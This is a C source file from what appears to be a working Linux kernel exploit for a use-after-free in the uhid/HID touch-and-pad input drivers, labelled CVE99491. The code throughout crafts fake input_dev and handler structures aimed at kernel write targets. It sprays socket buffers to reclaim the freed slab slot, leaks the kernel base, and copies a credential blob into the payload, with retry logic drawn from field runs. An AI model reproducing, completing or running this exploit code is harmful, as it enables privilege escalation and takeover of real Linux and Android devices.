    if (IH_EVENTS_OFF != 0)
        put64(h + IH_EVENTS_OFF, SYM_IHE_DEFAULT + slide); /* handle_events */
    put64(buf + C_OFF_P + IHANDLER_EVENT_OFF,
          SYM_INJECT_EVENT + slide);           /* handler->event */
    unsigned char *dv = buf + C_OFF_D;
    put64(dv + IDEV_EVBIT_OFF, (1ULL << etype) | (1ULL << EV_SW)); /* sweep: accept pad value too */
    put64(dv + IDEV_ABSBIT_OFF, 1ULL << abs_code);
    /* D->absinfo[abs_code].value is the write target; shifting the array
     * base by abs_code entries lets the uinput trigger rotate axes. */
    put64(dv + IDEV_ABSINFO_OFF,
          target - (unsigned long long)abs_code * ABSINFO_SIZE);
    put64(dv + IDEV_EVENT_OFF, 0);           /* event */
    put64(dv + IDEV_GRAB_OFF, 0);            /* grab */
    put32(dv + IDEV_EVENT_LOCK_OFF, 0);      /* event_lock */
    put64(dv + IDEV_HLIST_OFF, da + IDEV_HLIST_OFF); /* h_list self */
    put64(dv + IDEV_HLIST_OFF + 8, da + IDEV_HLIST_OFF);
    put32(dv + IDEV_NUM_VALS_OFF, 0);        /* num_vals */
    put32(dv + IDEV_MAX_VALS_OFF, 0x1000);   /* max_vals: no flush */
    put64(dv + IDEV_VALS_OFF, vals_target);  /* vals -> write target */
    dv[IDEV_INHIBITED_OFF] = 0;              /* inhibited */
    unsigned char *e = buf + C_OFF_E;
    put16(e + 0, etype);                     /* input_value{type,code,value} */
    put16(e + 2, ecode);
    put32(e + 4, (unsigned)evalue);
    if (g_cred_blob_on)
        memcpy(buf + C_OFF_FAKE, g_cred_blob, CRED_SIZE);
}

static void build_chain_payload(unsigned char *buf, unsigned long long base,
                                unsigned long long slide,
                                unsigned long long target,
                                unsigned long long vals_target, unsigned etype,
                                unsigned ecode, int evalue) {
    build_chain_payload_ex(buf, base, slide, target, vals_target, etype,
                           ecode, evalue, 0);
}

/* kmem-2k reclaim payload: starts the chain from the pad report. */
static int g_spray_udp;
static struct sockaddr_in g_spray_sa[64];

static void build_chain_uaf(unsigned char *buf, size_t len,
                            unsigned long long base) {
    unsigned long long evbit = 0x20;          /* EV_SW */
    unsigned long long swbit = 1UL << 14;     /* SW_MUTE_DEVICE */
    unsigned long long grab = base + UHID_DATA_OFF + C_OFF_H;
    unsigned long long vals = base + UHID_DATA_OFF + C_OFF_E;
    unsigned num_vals = 1;                    /* entry 0 pre-filled */
    unsigned max_vals = 2;                    /* append+sync+pass */

    int sh = g_spray_udp ? 48 : 0; /* 16 hh + 24 IP(+opts) + 8 UDP */
    if (getenv("CVE99491_SHIFT"))
        sh = atoi(getenv("CVE99491_SHIFT"));

    memset(buf, 0, len);
#define UAFW(off, ptr, n)                                                   \
    do {                                                                    \
        int o_ = (int)(off) - sh;                                           \
        if (o_ >= 0 && (size_t)o_ + (n) <= len)                             \
            memcpy(buf + o_, (ptr), (n));                                   \
    } while (0)
    /* evbit lives at object+40; with a UDP payload the first 44 bytes are
     * headers, so bits 0..31 come from the UDP length/checksum fields:
     * len 1588 -> length field 0x063C -> byte40 = 0x3C (EV_SW bit set). */
    if (!g_spray_udp)
        memcpy(buf + IDEV_EVBIT_OFF, &evbit, 8);
    UAFW(IDEV_SWBIT_OFF, &swbit, 8);
    UAFW(IDEV_GRAB_OFF, &grab, 8);
    UAFW(IDEV_NUM_VALS_OFF, &num_vals, 4);
    UAFW(IDEV_MAX_VALS_OFF, &max_vals, 4);
    UAFW(IDEV_VALS_OFF, &vals, 8);
#undef UAFW
}

/* --- UAF trigger devices (T/P pair, same as the probe) ----------------- */

static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static int spray_fd[CVE99491_SPRAY_PAIRS_MAX][2];

static int spray_setup(void) {
    /* 24 pairs x 2 MiB gives ~48 MiB of queued skbs, enough for the
     * free-CPU local phase plus the all-CPU chunks and fallback. */
    int rcv = 2097152;
    g_spray_udp = getenv("CVE99491_SPRAY_UDP") != NULL;
    for (int p = 0; p < (int)g_prof.spray_pairs; p++) {
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (g_spray_udp) {
            struct sockaddr_in sa;
            int ufd = socket(AF_INET, SOCK_DGRAM, 0);

            if (ufd < 0) {
                perror("udp socket");
                return -1;
            }
            memset(&sa, 0, sizeof(sa));
            sa.sin_family = AF_INET;
            sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            {
                /* The high byte of the source port lands on object+40
                 * (input_dev.evbit) and must keep EV_SW (0x20) set, so the
                 * port has to stay inside 0x3c00..0x3cff.  Scan for a free
                 * one instead of reusing a fixed value: a leftover parked
                 * process from an earlier run would collide. */
                int bound = 0;
                int start = (getpid() + p * 7) & 0xff;

                for (int k = 0; k < 256 && !bound; k++) {
                    sa.sin_port = htons((unsigned short)
                                        (0x3c00 + ((start + k) & 0xff)));
                    if (bind(ufd, (struct sockaddr *)&sa, sizeof(sa)) == 0)
                        bound = 1;
                    else if (errno != EADDRINUSE) {
                        perror("udp bind");
                        return -1;
                    }
                }
                if (!bound) {
                    fprintf(stderr, "udp bind: no free 0x3cxx port\n");
                    return -1;
                }
            }
            {
                /* 4 bytes of IP options push the UDP header to skb+40 so
                 * that object+40 (input_dev.evbit) is the UDP source port
                 * high byte, which we set to 0x3c (EV_SW bit). */
                unsigned char ipopt[4] = { 1, 1, 1, 0 };

                if (setsockopt(ufd, IPPROTO_IP, IP_OPTIONS, ipopt,
                               sizeof(ipopt)) < 0)
                    perror("udp ip_options");
            }
            {
                socklen_t sl = sizeof(sa);

                getsockname(ufd, (struct sockaddr *)&sa, &sl);
            }
            {
                int rb = 4194304;
                int sb = 4194304;

                setsockopt(ufd, SOL_SOCKET, SO_RCVBUF, &rb, sizeof(rb));
                setsockopt(ufd, SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
            }
            g_spray_sa[p] = sa;
            spray_fd[p][0] = ufd;
            continue;
        }
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++) {
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
        }
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    cpu_set_t saved, one;
    long per_cpu, rem;
    int ncpu = 0, idx = 0;

    if (sched_getaffinity(0, sizeof(saved), &saved) < 0)
        return -1;
    for (int c = 0; c < CPU_SETSIZE; c++)
        if (CPU_ISSET(c, &saved))
            ncpu++;
    if (ncpu <= 0)
        return -1;
    per_cpu = n / ncpu;
    rem = n % ncpu;
    for (int c = 0; c < CPU_SETSIZE; c++) {
        long count;

        if (!CPU_ISSET(c, &saved))
            continue;
        count = per_cpu + (idx < rem ? 1 : 0);
        idx++;
        CPU_ZERO(&one);
        CPU_SET(c, &one);
        sched_setaffinity(0, sizeof(one), &one);
        for (long i = 0; i < count; i++) {
            int p = (int)(i % (long)g_prof.spray_pairs);
            ssize_t wr = g_spray_udp ?
                sendto(spray_fd[p][0], buf, g_prof.spray_len, 0,
                       (struct sockaddr *)&g_spray_sa[p],
                       sizeof(g_spray_sa[p])) :
                write(spray_fd[p][0], buf, g_prof.spray_len);
            if (wr != (ssize_t)g_prof.spray_len) {
                perror("spray write");
                sched_setaffinity(0, sizeof(saved), &saved);
                return -1;
            }
        }
    }
    sched_setaffinity(0, sizeof(saved), &saved);
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    const long chunk = 384;
    long chunks = (n + chunk - 1) / chunk;
    long gap_us = chunks > 1 ? ms * 1000 / (chunks - 1) : 0;
    if (gap_us < 1000)
        gap_us = 1000;
    for (long c = 0; c < chunks; c++) {
        long k = (c == chunks - 1) ? n - chunk * (chunks - 1) : chunk;
        if (k > 0 && spray_fire(k, buf) < 0)
            return -1;
        if (c < chunks - 1)
            usleep(gap_us);
    }
    return 0;
}

/* Free every sprayed skb so the next attempt can reclaim the same slot. */
static void spray_drain(void) {
    static unsigned char tmp[65536];
    for (int p = 0; p < (int)g_prof.spray_pairs; p++) {
        int fd = g_spray_udp ? spray_fd[p][0] : spray_fd[p][1];

        if (fd < 0)
            continue;
        for (;;) {
            ssize_t n = recv(fd, tmp, sizeof(tmp), MSG_DONTWAIT);
            if (n <= 0)
                break;
        }
    }
}

/* --- anchor setup/leak helpers --------------------------------------- */

struct anchor {
    int fd;
    int evfd;
    unsigned char rdesc[4096];
    size_t rlen;
    char node[32];
};

static int anchor_create(struct anchor *a, unsigned index) {
    char phys[64];

    snprintf(phys, sizeof(phys), "uhid-anchor/%u/%d", index, (int)getpid());
    for (int attempt = 0; attempt < 3; attempt++) {
        char old[MAXEV][16];
        int nold = list_events(old);

        a->rlen = gen_rdesc(index, a->rdesc);
        a->fd = uhid_open();
        if (a->fd < 0) {
            usleep(20000);
            continue;
        }
        if (uhid_create(a->fd, NAME_ANCHOR, phys, 0x2200 + index, a->rdesc,
                        a->rlen) < 0) {
            close(a->fd);
            a->fd = -1;
            usleep(20000);
            continue;
        }
        if (find_new_event(old, nold, a->node, sizeof(a->node), 3000,
                           phys) < 0) {
            fprintf(stderr,
                    "[-] no evdev node for anchor index %u (attempt %d)\n",
                    index, attempt + 1);
            uhid_destroy(a->fd);
            close(a->fd);
            a->fd = -1;
            usleep(20000);
            continue;
        }
        a->evfd = open(a->node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        if (a->evfd < 0) {
            perror("open evdev");
            uhid_destroy(a->fd);
            close(a->fd);
            a->fd = -1;
            usleep(20000);
            continue;
        }
        if (!pump_until_start(a->fd, now_ms() + 2500)) {
            fprintf(stderr, "[-] probe did not start (index %u, attempt %d)\n",
                    index, attempt + 1);
            close(a->evfd);
            a->evfd = -1;
            uhid_destroy(a->fd);
            close(a->fd);
            a->fd = -1;
            usleep(20000);
            continue;
        }
        /* Keep one queued outq entry: the chain's outq[0] write relies on
         * the stale kernel pointer that a queued event leaves behind. */
        if (!getenv("CVE99491_NO_DRAIN"))
            pump_drain(a->fd, now_ms() + 500);
        return 0;
    }
    return -1;
}

static void anchor_close(struct anchor *a) {
    if (a->evfd >= 0)
        close(a->evfd);
    if (a->fd >= 0) {
        uhid_destroy(a->fd);
        close(a->fd);
    }
    a->fd = a->evfd = -1;
}

/* Leak one 32-bit word at index `index` from a fresh anchor. */
static int leak_word(unsigned index, unsigned *val) {
    for (int attempt = 0; attempt < 4; attempt++) {
        struct anchor a = { .fd = -1, .evfd = -1 };
        int rc = -1;

        if (anchor_create(&a, index) < 0) {
            anchor_close(&a);
            usleep(20000);
            continue;
        }
        for (int r = 0; r < 3; r++) {
            rc = leak_read(a.fd, a.evfd, NULL, 1, val);
            if (rc == 0)
                break;
            usleep(5000);
        }
        anchor_close(&a);
        if (rc == 0)
            return 0;
        usleep(10000);
    }
    return -1;
}

static unsigned long long combine_base(unsigned lo, unsigned hi) {
    /* The waitq self-pointer value is exactly base + 0x1178; the 64-bit
     * subtraction carries the borrow into the high word. */
    return (((unsigned long long)hi << 32) | lo) - UHID_WAITQ_SELF;
}

/* --- Tier-1 persistent chain: one teardown, then drain+respray ------- */

/*
 * The dangerous part of a fire is the semantic teardown of the T/P pair
 * (the pad still holds a dangling touch_input).  Tier 1 keeps the pair:
 * the first fire frees the touch input_dev once and reclaims the slot
 * with our skb; every later fire just drains our own skbs (the slot
 * returns to this CPU's freelist still carrying our payload, except the
 * SLUB freepointer at offset 1024 which no critical field uses), re-
 * sprays a few dozen skbs and re-triggers.  The pad is never destroyed.
 */
struct pchain {
    struct anchor *a;
    unsigned long long base, slide;
    unsigned long long touch_dev; /* captured touch input_dev (oracle) */
    int pad_fd;
    int started;
    int touch_known;
    int oracle_live; /* kmem probe left enabled for retrigger checks */
};

/* tracefs kmem oracle (implemented after the trace helpers). */
static int trace_wr(const char *path, const char *s);
static void trace_reset(void);
static int oracle_capture_begin(void);
static int oracle_rearm(void);

static int oracle_capture_cands(unsigned long long out[3], int *n);
static int oracle_free_alloc(const unsigned long long *cand, int ncand,
                             int *idx, int *cpu_out, int *alloc_hit);
static int oracle_spray_begin(void);
static int oracle_spray_match(unsigned long long ptr, int cpu);
static void oracle_end(void);
static void oracle_shutdown(void);
static int reclaim_calib_write(long depth, const char *pattern);
static int reclaim_calib_load(long *depth, const char *pattern);
static int reclaim_sysfs_bound(unsigned long *bound);

/* Every fire is a 99491 UAF dance; the run sets a bounded budget (64). */
static long g_fires;
static long g_t_start_ms;
static long now_ms(void);
static long g_fire_cap; /* 0 = uncapped */
static long g_spread_ms; /* >0: refires spray across all CPUs */
static int g_cand_cpu = -1; /* CPU where the async probe allocated the victim */
static unsigned long long g_dbg_site, g_dbg_req, g_dbg_alloc, g_dbg_ptr;
static int g_dbg_kind, g_dbg_count;

static int pin_cpu(int cpu) {
    cpu_set_t set;

    if (cpu < 0 || cpu >= CPU_SETSIZE)
        return -1;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}

static int fire_take(void) {
    if (g_fire_cap && g_fires >= g_fire_cap) {
        PLOG("fire budget exhausted (%ld)\n", g_fires);
        return -1;
    }
    g_fires++;
    return 0;
}

/* Send n skbs on the current CPU (no affinity changes). */
static int spray_local(long n, const unsigned char *buf) {
    long sent = 0;
    while (sent < n) {
        int any = 0;
        for (int k = 0; k < (int)g_prof.spray_pairs && sent < n; k++) {
            if (spray_fd[k][0] < 0)
                continue;
            any = 1;
            if (g_spray_udp) {
                if (sendto(spray_fd[k][0], buf, g_prof.spray_len, 0,
                           (struct sockaddr *)&g_spray_sa[k],
                           sizeof(g_spray_sa[k])) < 0)
                    return -1;
            } else if (send(spray_fd[k][0], buf, g_prof.spray_len, 0) < 0) {
                return -1;
            }
            sent++;
        }
        if (!any)
            break;
    }
    return sent == n ? 0 : -1;
}

static int pchain_first(struct pchain *pc, unsigned long long target,
                        unsigned etype, unsigned ecode, int evalue,
                        long spray_n, long spread_ms) {
    unsigned char *pl = malloc(4096);
    unsigned char *sp = malloc(g_prof.spray_len);
    char old[MAXEV][16], node[32] = "", node_name[64] = "";
    int fd_t = -1, evfd = -1, nold, held = 0;
    int ev_close = -1, oracle_armed = 0;
    int free_cpu = -1, sniff_hit = 0;
    long ev_el = 0;
    struct evdev_close_watch ecw = { .fd = -1, .wd = -1 };
    int rc = -1;

    if (fire_take() < 0)
        goto out;
    if (!pl || !sp)
        goto out;
    build_chain_payload(pl, pc->base, pc->slide, target,
                        (etype == EV_ABS) ? (pc->base + UHID_DATA_OFF + C_OFF_SCRATCH)
                                          : target,
                        etype, ecode, evalue);
    if (uhid_input2(pc->a->fd, pl, 1) < 0)
        goto out;
    usleep(20000);
    unsigned long long touch_dev = 0;
    unsigned long long cand[3] = { 0, 0, 0 };
    int ncand = 0;
    int oracle_ok = 0;

    nold = list_events(old);
    fd_t = uhid_open();
    if (fd_t < 0)
        goto out;
    if (oracle_capture_begin() != 0) {
        PLOG("oracle capture begin failed\n");
        printf("[!] oracle capture unavailable\n");
        oracle_shutdown();
        if (!getenv("CVE99491_DETERMINISTIC")) {
            printf("[!] blind reclaim disabled; aborting before any "
                   "destructive step\n");
            PLOG("abort: oracle unavailable (blind reclaim off)\n");
            fflush(NULL);
            goto out;
        }
        printf("[!] CVE99491_DETERMINISTIC set: continuing without oracle "
               "(experimental)\n");
        PLOG("explicit deterministic blind reclaim without oracle\n");
        if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                        sizeof(rdesc_touch)) < 0)
            goto out;
        pump_until_start(fd_t, now_ms() + 1500);
    } else {
        /* Capture retry.  The ring is sometimes too busy to show three
         * same-site 2k allocations on the first pass: the field runs that
         * looked "extremely slow" on 2026-12-04 were exactly the ones where
         * this failed on the first try and fell through to the blind
         * deterministic reclaim (which sprays hard and can panic).
         * Recreating the probe device and re-reading costs ~80 ms. */
        for (int ctry = 0; ctry < 4 && !oracle_ok; ctry++) {
            if (ctry) {
                close(fd_t);
                fd_t = uhid_open();
                if (fd_t < 0)
                    break;
                usleep(30000);
                /* RE-ARM, or attempts 2..4 are guaranteed to fail.
                 *
                 * oracle_capture_begin() -- which enables the kmem events,
                 * resets the ring and sets tracing_on=1 -- runs ONCE, before
                 * this loop.  oracle_capture_cands() then writes tracing_on=0
                 * as its first action and never restores it, so after a failed
                 * attempt the probe is off: the freshly created uhid device
                 * records no kmem events at all and the ring still holds the
                 * previous attempt's noise.
                 *
                 * Net effect of the R32 retry as shipped: try 1 was a real
                 * attempt, tries 2..4 re-read a stale ring with tracing off.
                 * That is why "4 retries" still produced runs where all four
                 * failed -- the retries never had a chance.
                 *
                 * Re-arming resets the ring too, so each attempt sees only its
                 * own device's allocations instead of a mixture. */
                if (oracle_rearm() != 0) {
                    PLOG("oracle re-arm failed at try %d\n", ctry + 1);
                    printf("[!] oracle re-arm try %d failed\n", ctry + 1);
                    break;
                }
            }
            if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101,
                            rdesc_touch, sizeof(rdesc_touch)) < 0) {
                usleep(30000);
                continue;
            }
            pump_until_start(fd_t, now_ms() + 1500);
            usleep(50000);
            if (oracle_capture_cands(cand, &ncand) == 0) {
                oracle_ok = 1;
                touch_dev = cand[1];
                PLOG("oracle cand=%#llx,%#llx,%#llx (try %d)\n", cand[0],
                     cand[1], cand[2], ctry + 1);
                printf("[+] oracle cand try %d\n", ctry + 1);
            } else {
                PLOG("oracle capture try %d failed\n", ctry + 1);
                printf("[!] oracle capture try %d failed\n", ctry + 1);
            }
        }
        if (!oracle_ok) {
            PLOG("oracle capture failed; deterministic spray\n");
            printf("[!] oracle capture failed after retries\n");
            /* Blind reclaim: without the oracle we cannot tell whether the
             * spray actually took the freed 2k slot, so the next pad report
             * may land on an unrelated object -- that is a kernel panic, not
             * a failed run.  Field 2026-12-04: exactly this line, then the
             * device rebooted before any log could be pulled.
             * Default is therefore a clean abort; CVE99491_DETERMINISTIC=1
             * re-enables the old behaviour for experiments. */
            if (!getenv("CVE99491_DETERMINISTIC")) {
                printf("[!] blind reclaim disabled; aborting before any "
                       "destructive step\n");
                PLOG("abort: oracle capture required (blind reclaim off)\n");
                fflush(NULL);
                oracle_end();
                goto out;
            }
            printf("[!] CVE99491_DETERMINISTIC set: continuing with blind "
                   "reclaim (experimental)\n");
            PLOG("explicit deterministic blind reclaim after capture failure\n");
        }
        oracle_end();
    }
    {
        int found = 0;

        for (int attempt = 0; attempt < 5 && !found; attempt++) {
            if (find_touch_node(old, nold, node, sizeof(node), node_name,
                                sizeof(node_name)) == 0)
                found = 1;
            else
                usleep(100000);
        }
        if (found) {
            evfd = open(node, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
            if (evfd >= 0) {
                held = 1;
                PLOG("hold %s (%s)\n", node, node_name);
            } else {
                PLOG("hold open %s failed: %s\n", node, strerror(errno));
            }
        } else {
            PLOG("no touch evdev after retry\n");
        }
    }
    if (!held) {
        /* Without the evdev ref the teardown frees the input_dev on an
         * uncontrolled CPU; never run the blind trigger in that state. */
        printf("[-] touch evdev unavailable; not triggering\n");
        goto out;
    }
    if (evfd >= 0) {
        if (evdev_watch_open(&ecw, node) == 0)
            PLOG("close watch %s\n", node);
        else
            PLOG("close watch failed: %s\n", strerror(errno));
    }
    pc->pad_fd = uhid_open();
    if (pc->pad_fd < 0)
        goto out;
    if (uhid_create(pc->pad_fd, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    pump_until_start(pc->pad_fd, now_ms() + 1500);

    /* The touch input_dev is held alive by our evdev fd.  Destroying the
     * UHID device leaves the pad's shared->touch_input dangling but does
     * not kfree the input_dev; once InputReader has dropped its own fd,
     * our close() is the last reference and performs the kfree on this
     * CPU.  The following same-CPU burst then lands on that slot. */
    build_chain_uaf(sp, g_prof.spray_len, pc->base);
    uhid_destroy(fd_t); /* the single semantic teardown for this anchor */
    close(fd_t);
    fd_t = -1;
    if (ecw.fd >= 0) {
        ev_close = evdev_watch_wait(&ecw, (long)g_prof.spray_hold_wait_ms,
                                    &ev_el);
        PLOG("close watch ev=%d elapsed=%ld\n", ev_close, ev_el);
        evdev_watch_close(&ecw);
        if (ev_close <= 0) {
            printf("[-] close watch timeout; not triggering\n");
            goto out;
        }
    } else {
        long wait_ms = held ? (long)g_prof.spray_hold_wait_ms
                            : (long)g_prof.spray_wait_ms;

        if (wait_ms > 0)
            usleep((useconds_t)wait_ms * 1000);
    }
    if (held && g_prof.spray_fill > 0)
        (void)spray_local((long)g_prof.spray_fill, sp);
    /* Arm the kmem oracle before the close, so the freed slot is not
     * exposed to background allocations during the trace setup. */
    if (oracle_ok) {
        if (oracle_spray_begin() == 0) {
            oracle_armed = 1;
        } else {
            PLOG("oracle arm failed; deterministic spray\n");
            oracle_ok = 0;
        }
    }
    if (evfd >= 0) {
        close(evfd); /* last evdev ref: kfree on this CPU */
        evfd = -1;
    }
    if (oracle_armed && ncand == 3) {
        int idx = -1;
        int ahit = 0;

        /* The slot is hottest immediately after the free: take a sniff
         * chunk before the trace scan can let a background allocation
         * steal it.  The scan reads one ring pass and reports both the
         * close-time kfree and whether the sniff already owns the slot. */
        (void)spray_fire((long)g_prof.spray_burst_step, sp);
        if (oracle_free_alloc(cand, ncand, &idx, &free_cpu, &ahit) == 0) {
            touch_dev = cand[idx];
            sniff_hit = ahit;
            PLOG("oracle touch free cand[%d]=%#llx cpu=%d sniff_hit=%d\n",
                 idx, touch_dev, free_cpu, sniff_hit);
            PLOG("dbg cand-hit records=%d ptr=%#llx kind=%d site=%#llx req=%#llx alloc=%#llx\n",
                 g_dbg_count, g_dbg_ptr, g_dbg_kind, g_dbg_site, g_dbg_req,
                 g_dbg_alloc);
        } else {
            free_cpu = -1;
            PLOG("oracle touch free not found; heuristic cand[1]=%#llx\n",
                 touch_dev);
        }
        if (trace_wr(TR_PATH "/tracing_on", "1") != 0) {
            oracle_end();
            goto out;
        }
    }
    {
        long cap = spray_n > 0 ? spray_n : (long)g_prof.spray_count;
        long burst = cap;

        if (burst < (long)g_prof.spray_burst_min)
            burst = (long)g_prof.spray_burst_min;
        if (cap < burst)
            cap = burst;
        const char *pattern = "all-cpu";

        if (oracle_ok && oracle_armed) {
            int hit = sniff_hit;
            long total = sniff_hit ? (long)g_prof.spray_burst_step : 0;
            int scan_cpu = -1;

            /* The freed object's slab may be cold (not the freeing CPU's
             * active slab); the all-CPU chunks only give that CPU 1/8 of
             * the volume.  Hit the kfree CPU locally first, in scanned
             * chunks, so the spray walks its partial lists deeply. */
            if (!hit && free_cpu >= 0) {
                cpu_set_t saved, one;
                long local_total = 0;

                if (sched_getaffinity(0, sizeof(saved), &saved) == 0) {
                    CPU_ZERO(&one);
                    CPU_SET(free_cpu, &one);
                    if (sched_setaffinity(0, sizeof(one), &one) == 0) {
                        long lcap = 4096;

                        while (!hit && local_total < lcap) {
                            long k = (long)g_prof.spray_burst_step;

                            if (k > lcap - local_total)
                                k = lcap - local_total;
                            if (spray_local(k, sp) < 0)
                                break;
                            local_total += k;
                            hit = oracle_spray_match(touch_dev, free_cpu);
                            if (!hit && local_total < lcap &&
                                trace_wr(TR_PATH "/tracing_on", "1") != 0)
                                break;
                        }
                        sched_setaffinity(0, sizeof(saved), &saved);
                    }
                }
                PLOG("oracle local cpu=%d skbs=%ld hit=%d\n", free_cpu,
                     local_total, hit);
                if (hit)
                    total = local_total;
            }
            /* The victim slab page may still be frozen on the CPU where
             * the async HID probe allocated it; spend a chunk there. */
            if (!hit && g_cand_cpu >= 0 && g_cand_cpu != free_cpu) {
                cpu_set_t saved2, one2;
                long lt2 = 0;

                if (sched_getaffinity(0, sizeof(saved2), &saved2) == 0) {
                    CPU_ZERO(&one2);
                    CPU_SET(g_cand_cpu, &one2);
                    if (sched_setaffinity(0, sizeof(one2), &one2) == 0) {
                        long lcap = 4096;

                        while (!hit && lt2 < lcap) {
                            long k = (long)g_prof.spray_burst_step;

                            if (k > lcap - lt2)
                                k = lcap - lt2;
                            if (spray_local(k, sp) < 0)
                                break;
                            lt2 += k;
                            hit = oracle_spray_match(touch_dev, g_cand_cpu);
                            if (!hit && lt2 < lcap &&
                                trace_wr(TR_PATH "/tracing_on", "1") != 0)
                                break;
                        }
                        sched_setaffinity(0, sizeof(saved2), &saved2);
                    }
                }
                PLOG("oracle alloc-cpu cpu=%d skbs=%ld hit=%d\n",
                     g_cand_cpu, lt2, hit);
                if (hit)
                    total = lt2;
            }
            while (!hit && total < cap) {
                long k = (long)g_prof.spray_burst_step;

                if (k > cap - total)
                    k = cap - total;
                if (spray_fire(k, sp) < 0) {
                    oracle_end();
                    goto out;
                }
                total += k;
                hit = oracle_spray_match(touch_dev, scan_cpu);
                if (!hit && total < cap &&
                    trace_wr(TR_PATH "/tracing_on", "1") != 0) {
                    oracle_end();
                    goto out;
                }
            }
            if (!hit && held && ev_close > 0) {
                /* The close event proves the evdev ref was dropped, but
                 * not that the freed touch slot carries our skb.  Run one
                 * deterministic burst and require the oracle to confirm
                 * an skb allocation at the captured touch pointer before
                 * triggering: a blind pad report would dereference an
                 * unowned object and can panic. */
                PLOG("oracle miss; verified fallback burst\n");
                printf("[!] oracle miss; close event seen, verified "
                       "fallback\n");
                if (oracle_spray_begin() != 0) {
                    oracle_end();
                    goto out;
                }
                if (spray_fire(burst, sp) < 0) {
                    oracle_end();
                    goto out;
                }
                total += burst;
                usleep(20000);
                hit = oracle_spray_match(touch_dev, -1);
                if (!hit) {
                    PLOG("oracle fallback unconfirmed; not triggering\n");
                    printf("[-] oracle fallback unconfirmed; not triggering\n");
                }
            }
            if (!hit) {
                oracle_end();
                PLOG("oracle miss touch=%#llx depth=%ld pattern=%s\n",
                     touch_dev, total, pattern);
                printf("[-] oracle miss: target slot not our skb\n");
                goto out;
            }
            /* Keep the kmem probe enabled (tracing off) so every later
             * pad retrigger can be checked against touch_dev. */
            trace_wr(TR_PATH "/tracing_on", "0");
            pc->touch_dev = touch_dev;
            pc->touch_known = 1;
            pc->oracle_live = 1;
            PLOG("oracle hit touch=%#llx depth=%ld pattern=%s\n",
                 touch_dev, total, pattern);
            printf("[+] oracle hit: target slot reclaimed by our skb "
                   "(depth %ld)\n", total);
            /* Only persist a sane depth.  A stray "hit" deep in the
             * fallback ladder (e.g. 3136) used to be written out and then
             * re-loaded on every later run, inflating the spray burst until
             * the reclaim could no longer be deterministic — a failure that
             * survived reboots and reinstalls (field, 12-02). */
            if (total > 0 && total <= 1024) {
                if (reclaim_calib_write(total, pattern) != 0)
                    PLOG("calib write failed\n");
            } else {
                PLOG("calib depth %ld not persisted (out of range)\n", total);
            }
        } else {
            long cd = 0;
            unsigned long sysb = 0;

            if (reclaim_calib_load(&cd, pattern) == 0 && cd > 0 && cd <= 1024) {
                long want = cd * 4;

                if (want > burst)
                    burst = want;
                PLOG("calib depth=%ld burst=%ld pattern=%s\n", cd, burst,
                     pattern);
            }
            if (reclaim_sysfs_bound(&sysb) == 0 && sysb > 0) {
                if (sysb > 8192) {
                    PLOG("sysfs bound=%lu exceeds cap, using 8192\n", sysb);
                    sysb = 8192;
                }
                if ((long)sysb > burst)
                    burst = (long)sysb;
            }
            if (burst > 8192)
                burst = 8192;
            if (spray_fire(burst, sp) < 0)
                goto out;
        }
    }
    usleep(10000);
    {
        /* Spray first, then trigger a few times; the self-cell loop adds
         * its own refires if the first trigger did not land. */
        unsigned char rep[2] = { 0x02, 0x02 };
        for (int r = 0; r < (int)g_prof.spray_trigger_rounds; r++) {
            (void)uhid_input_raw(pc->pad_fd, rep, sizeof(rep));
            usleep(25000);
        }
    }
    usleep(100000);
    pc->started = 1;
    rc = 0;
out:
    evdev_watch_close(&ecw);
    if (rc < 0) {
        /* never destroy the pad: the touch sibling may already be gone */
        if (fd_t >= 0) {
            uhid_destroy(fd_t);
            close(fd_t);
        }
        if (pc->pad_fd >= 0) {
            close(pc->pad_fd);
            pc->pad_fd = -1;
        }
    }
    if (evfd >= 0) {
        close(evfd);
        evfd = -1;
    }
    free(sp);
    free(pl);
    return rc;
}

